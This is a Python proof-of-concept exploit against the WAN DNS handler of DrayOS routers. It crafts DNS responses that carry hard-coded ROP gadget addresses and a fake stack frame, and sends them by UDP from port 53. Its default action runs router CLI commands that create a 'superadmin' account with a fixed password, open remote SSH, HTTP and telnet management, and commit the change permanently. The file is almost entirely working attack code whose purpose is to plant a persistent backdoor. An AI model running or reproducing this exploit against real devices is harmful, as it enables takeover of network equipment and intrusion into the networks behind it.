#!/usr/bin/env python3
from __future__ import annotations

import argparse
import errno
import hashlib
import ipaddress
import socket
import struct
import time


# The code addresses below are taken from the tested soho2962.bin.
PIVOT_GADGET = 0x40208648
LOAD_X7_GADGET = 0x4028278C
CALL_X7_GADGET = 0x4096242C
CLI_WRAPPER = 0x40319390
LAN_EVENT_LOOP = 0x4093EED8
STACK_RESTORE_GADGET = 0x402BC790

# The addresses below are from the fixed task-stack layout of the standard
# two-layer emulation for platform=x86.
X86_DECODER_TEXT = 0x448E4600
X86_SAFE_FAKE = 0x448E4A20
X86_ORIGINAL_LAN_FRAME = 0x448E4C90

SECONDARY_OUTPUT_SIZE = 0xFC
SECONDARY_FORCED_DOTS = (0x3E, 0x3F, 0x7E, 0x7F, 0xBE, 0xBF, 0xFB)
QNAME = b"a"

# Fixed layout inside the fake frame: the command starts at 0xc0, offset 0xfa
# holds the NUL terminator, and 0xfb is a dot always produced by the DNS
# decoder, so a single packet can carry at most 58 non-NUL bytes.
METADATA_OFFSET = 0x80
WRAPPER_POINTER_OFFSET = METADATA_OFFSET + 0x10
COMMAND_POINTER_OFFSET = METADATA_OFFSET + 0x1C
RESTORE_FRAME_OFFSET = 0x60
COMMAND_OFFSET = 0xC0
COMMAND_LIMIT = 58

DEFAULT_TARGET_IP = "192.168.102.15"
DEFAULT_ROUND_INTERVAL = 1.5
COMMIT_CLI_COMMAND = b"sys commit"


def ipv4(text: str) -> str:
    try:
        return str(ipaddress.IPv4Address(text))
    except ipaddress.AddressValueError as exc:
        raise argparse.ArgumentTypeError(str(exc)) from exc


def u32(data: bytes, offset: int) -> int:
    return struct.unpack_from("<I", data, offset)[0]


def u64(data: bytes, offset: int) -> int:
    return struct.unpack_from("<Q", data, offset)[0]


def profile_addresses(platform: str) -> dict[str, int]:
    stack_shift = 0 if platform == "x86" else 0x20000
    safe_fake = X86_SAFE_FAKE + stack_shift
    return {
        "decoder_text": X86_DECODER_TEXT + stack_shift,
        "safe_fake": safe_fake,
        "original_lan_frame": X86_ORIGINAL_LAN_FRAME + stack_shift,
        "command": safe_fake + COMMAND_OFFSET,
    }


def build_cli_command(command: bytes) -> bytes:
    if len(command) > COMMAND_LIMIT:
        raise ValueError(
            f"CLI command is {len(command)} bytes; the single-packet "
            f"layout allows at most {COMMAND_LIMIT} bytes"
        )
    return command.ljust(COMMAND_LIMIT, b" ")


def build_parent_frame(command: bytes, addresses: dict[str, int]) -> bytes:
    if len(command) != COMMAND_LIMIT or b"\x00" in command:
        raise ValueError("internal CLI command must be exactly 58 non-NUL bytes")

    fake = addresses["safe_fake"]
    metadata = fake + METADATA_OFFSET
    frame = bytearray(b"P" * SECONDARY_OUTPUT_SIZE)

    struct.pack_into("<Q", frame, 0x00, metadata)
    struct.pack_into("<Q", frame, 0x08, LOAD_X7_GADGET)

    struct.pack_into("<Q", frame, 0x20, metadata)
    struct.pack_into("<Q", frame, 0x28, CALL_X7_GADGET)

    struct.pack_into("<Q", frame, 0x40, addresses["original_lan_frame"])
    struct.pack_into("<Q", frame, 0x48, STACK_RESTORE_GADGET)

    struct.pack_into("<Q", frame, WRAPPER_POINTER_OFFSET, CLI_WRAPPER)
    struct.pack_into("<I", frame, COMMAND_POINTER_OFFSET, addresses["command"])

    struct.pack_into(
        "<Q", frame, RESTORE_FRAME_OFFSET,
        addresses["original_lan_frame"],
    )
    struct.pack_into(
        "<Q", frame, RESTORE_FRAME_OFFSET + 0x08,
        LAN_EVENT_LOOP,
    )

    frame[COMMAND_OFFSET:COMMAND_OFFSET + COMMAND_LIMIT] = command
    frame[COMMAND_OFFSET + COMMAND_LIMIT] = 0

    for offset in SECONDARY_FORCED_DOTS:
        frame[offset] = ord(".")
    return bytes(frame)


def encode_secondary_as_primary_labels(output: bytes) -> tuple[bytes, ...]:
    text = bytearray(b"?" * 0xFD)
    text[0x00] = 63
    text[0x01:0x40] = output[0x00:0x3F]
    text[0x40] = 63
    text[0x41:0x80] = output[0x40:0x7F]
    text[0x80] = 63
    text[0x81:0xC0] = output[0x80:0xBF]
    text[0xC0] = 59
    text[0xC1:0xFC] = output[0xC0:0xFB]

    for offset in (0x3F, 0x7F, 0xBF, 0xFC):
        text[offset] = ord(".")
    labels = (
        bytes(text[0x00:0x3F]),
        bytes(text[0x40:0x7F]),
        bytes(text[0x80:0xBF]),
        bytes(text[0xC0:0xFC]),
    )
    if tuple(map(len, labels)) != (63, 63, 63, 60):
        raise AssertionError("primary label lengths are not 63/63/63/60")
    return labels


def build_fifth_label(addresses: dict[str, int]) -> bytes:
    fifth = bytearray(b"V" * 63)
    fifth[14] = 1
    struct.pack_into("<I", fifth, 15, 6)
    struct.pack_into("<I", fifth, 19, 0)
    struct.pack_into("<I", fifth, 27, addresses["safe_fake"] - 2)
    struct.pack_into("<I", fifth, 31, addresses["decoder_text"] - 1)
    struct.pack_into("<Q", fifth, 35, addresses["safe_fake"])
    struct.pack_into("<Q", fifth, 43, PIVOT_GADGET)
    return bytes(fifth)


def verify_frame(frame: bytes, command: bytes,
                 addresses: dict[str, int]) -> None:
    fake = addresses["safe_fake"]
    metadata = fake + METADATA_OFFSET
    expected = {
        "first pivot x29": (u64(frame, 0x00), metadata),
        "first pivot PC": (u64(frame, 0x08), LOAD_X7_GADGET),
        "load gadget x29": (u64(frame, 0x20), metadata),
        "load gadget PC": (u64(frame, 0x28), CALL_X7_GADGET),
        "call return x29": (
            u64(frame, 0x40), addresses["original_lan_frame"]
        ),
        "call return PC": (u64(frame, 0x48), STACK_RESTORE_GADGET),
        "CLI wrapper": (u64(frame, WRAPPER_POINTER_OFFSET), CLI_WRAPPER),
        "CLI string": (
            u32(frame, COMMAND_POINTER_OFFSET), addresses["command"]
        ),
        "final x29": (
            u64(frame, RESTORE_FRAME_OFFSET),
            addresses["original_lan_frame"],
        ),
        "final PC": (
            u64(frame, RESTORE_FRAME_OFFSET + 0x08),
            LAN_EVENT_LOOP,
        ),
    }
    wrong = {name: pair for name, pair in expected.items() if pair[0] != pair[1]}
    if wrong:
        raise AssertionError(f"fake-frame field self-check failed: {wrong}")

    restored_sp = fake + RESTORE_FRAME_OFFSET + 0x10 + 0x200
    if restored_sp != addresses["original_lan_frame"]:
        raise AssertionError(
            f"final SP calculation error: {restored_sp:#x} != "
            f"{addresses['original_lan_frame']:#x}"
        )

    embedded = frame[COMMAND_OFFSET:COMMAND_OFFSET + COMMAND_LIMIT + 1]
    if embedded != command + b"\x00":
        raise AssertionError("CLI string in the fake frame was corrupted")

    labels = encode_secondary_as_primary_labels(frame)
    primary = b".".join(labels) + b"."
    if len(primary) != 0xFD:
        raise AssertionError("first decode result length is not 0xfd")

    decoded = bytearray()
    cursor = 0
    for expected_length in (63, 63, 63, 59):
        length = primary[cursor]
        if length != expected_length:
            raise AssertionError("second decode label length is incorrect")
        cursor += 1
        decoded.extend(primary[cursor:cursor + length])
        cursor += length
        decoded.append(ord("."))
    if bytes(decoded) != frame:
        raise AssertionError(
            "second decode model did not reproduce the expected fake frame"
        )


def build_dns(platform: str, command_text: bytes,
              transaction_id: int) -> tuple[bytes, bytes]:
    command = build_cli_command(command_text)
    addresses = profile_addresses(platform)
    frame = build_parent_frame(command, addresses)
    verify_frame(frame, command, addresses)

    labels = encode_secondary_as_primary_labels(frame) + (
        build_fifth_label(addresses),
    )
    rdata = b"".join(bytes((len(label),)) + label for label in labels) + b"\x00"

    header = struct.pack("!HHHHHH", transaction_id, 0x8180, 1, 1, 0, 0)
    qname = bytes((len(QNAME),)) + QNAME + b"\x00"
    question = qname + struct.pack("!HH", 1, 1)
    answer = b"\xc0\x0c" + struct.pack("!HHIH", 5, 1, 0, len(rdata)) + rdata
    dns = header + question + answer
    if len(dns) != 349:
        raise AssertionError(f"unexpected DNS payload length: {len(dns)}")
    return dns, command


def route_source_ip(target_ip: str) -> str:
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        probe.connect((target_ip, 53000))
        return probe.getsockname()[0]


def nonnegative_float(text: str) -> float:
    try:
        value = float(text)
    except ValueError as exc:
        raise argparse.ArgumentTypeError("must be a number") from exc
    if value < 0:
        raise argparse.ArgumentTypeError("must not be negative")
    return value


def main() -> int:
    parser = argparse.ArgumentParser(
        description=(
            "Send UDP DNS responses that execute fixed CLI commands on a "
            "vulnerable DrayOS WAN DNS handler."
        ),
        add_help=False,
    )
    parser.add_argument("-h", "--help", action="help",
                        help="show this help message and exit")
    parser.add_argument(
        "--platform", choices=("x86", "xdpdk", "cavium"), default="cavium",
        help=(
            "DrayOS task-stack address layout (default: %(default)s, the "
            "real-device platform; use x86 for the emulation)"
        ),
    )
    parser.add_argument(
        "--target-ip", type=ipv4, default=DEFAULT_TARGET_IP,
        help="target WAN1 address (default: %(default)s)",
    )
    parser.add_argument(
        "--source-ip", type=ipv4,
        help=(
            "WAN address of the test host; if omitted, the kernel selects "
            "the source address from the route to the target"
        ),
    )
    parser.add_argument(
        "--interval", type=nonnegative_float,
        default=DEFAULT_ROUND_INTERVAL,
        help="seconds between consecutive trigger packets (default: %(default)s)",
    )
    parser.add_argument(
        "--action", choices=("adduser", "deluser"), default="adduser",
        help="fixed CLI action to execute (default: %(default)s)",
    )
    args = parser.parse_args()

    try:
        if args.action == "adduser":
            cli_sequence = (
                "sys adminuser Local 1".encode(),
                "sys adminuser edit 8 superadmin qwe123!@#".encode(),
                "mngt wanlogin enable".encode(),
                "mngt rmtcfg enable".encode(),
                "mngt rmtcfg wan_interface 1 2 3 4".encode(),
                "mngt rmtcfg ssh on".encode(),
                "mngt rmtcfg http on".encode(),
                "mngt rmtcfg telnet on".encode(),
                COMMIT_CLI_COMMAND,
            )
        elif args.action == "deluser":
            cli_sequence = (
                "sys adminuser delete 8".encode(),
                "mngt wanlogin disable".encode(),
                "mngt rmtcfg disable".encode(),
                "mngt rmtcfg ssh off".encode(),
                "mngt rmtcfg http off".encode(),
                "mngt rmtcfg telnet off".encode(),
                COMMIT_CLI_COMMAND,
            )
        else:
            raise ValueError(f"unknown --action={args.action}")
        payloads = [
            build_dns(args.platform, command, 0x1234 + index)
            for index, command in enumerate(cli_sequence)
        ]
    except (AssertionError, OSError, ValueError) as exc:
        parser.error(str(exc))

    for index, (_dns, command) in enumerate(payloads, start=1):
        print(f"Fixed CLI {index}: {command.rstrip().decode('ascii')}")
    print(
        f"Command slot: {COMMAND_LIMIT} bytes per packet "
        "(short commands padded with trailing spaces)"
    )
    print(
        "Stack restore: SP/x29 -> "
        f"{profile_addresses(args.platform)['original_lan_frame']:#x}"
    )
    print(f"Trigger packet: {args.source_ip or 'auto'}:53 -> {args.target_ip}:53000")
    for index, (dns, _command) in enumerate(payloads, start=1):
        print(
            f"DNS {index}: {len(dns)} bytes, "
            f"sha256={hashlib.sha256(dns).hexdigest()}"
        )

    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        udp.bind((args.source_ip or "", 53))
    except PermissionError:
        parser.error(
            "binding UDP source port 53 requires root or CAP_NET_BIND_SERVICE"
        )
    except OSError as exc:
        if args.source_ip is None and exc.errno == errno.EADDRINUSE:
            # A local DNS stub may already hold UDP/53; bind the route-selected
            # WAN address instead of the wildcard address.
            try:
                fallback_ip = route_source_ip(args.target_ip)
                udp.close()
                udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                udp.bind((fallback_ip, 53))
            except OSError as fallback_exc:
                parser.error(str(fallback_exc))
        else:
            parser.error(str(exc))

    sent_packets = 0
    expected_packets = len(payloads)
    try:
        for step_number, (dns, command) in enumerate(payloads, start=1):
            sent = udp.sendto(dns, (args.target_ip, 53000))
            print(
                f"{step_number}/{len(payloads)}] sent {sent} bytes: "
                f"{command.rstrip().decode('ascii')}",
                flush=True,
            )
            sent_packets += 1
            time.sleep(args.interval)
    finally:
        udp.close()

    print(f"Send result: complete ({sent_packets}/{expected_packets} trigger packets)")
    print("Manual confirmation: log in to the WAN side at the target address with the account above.")
    print(
        f"Try logging in: telnet {args.target_ip} / "
        f"ssh {args.target_ip} / curl https://{args.target_ip}"
    )
    print("Username/password: superadmin    qwe123!@#")
    print(
        "Note: this PoC modifies persistent configuration; "
        "a completed send does not confirm the vulnerability was triggered."
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
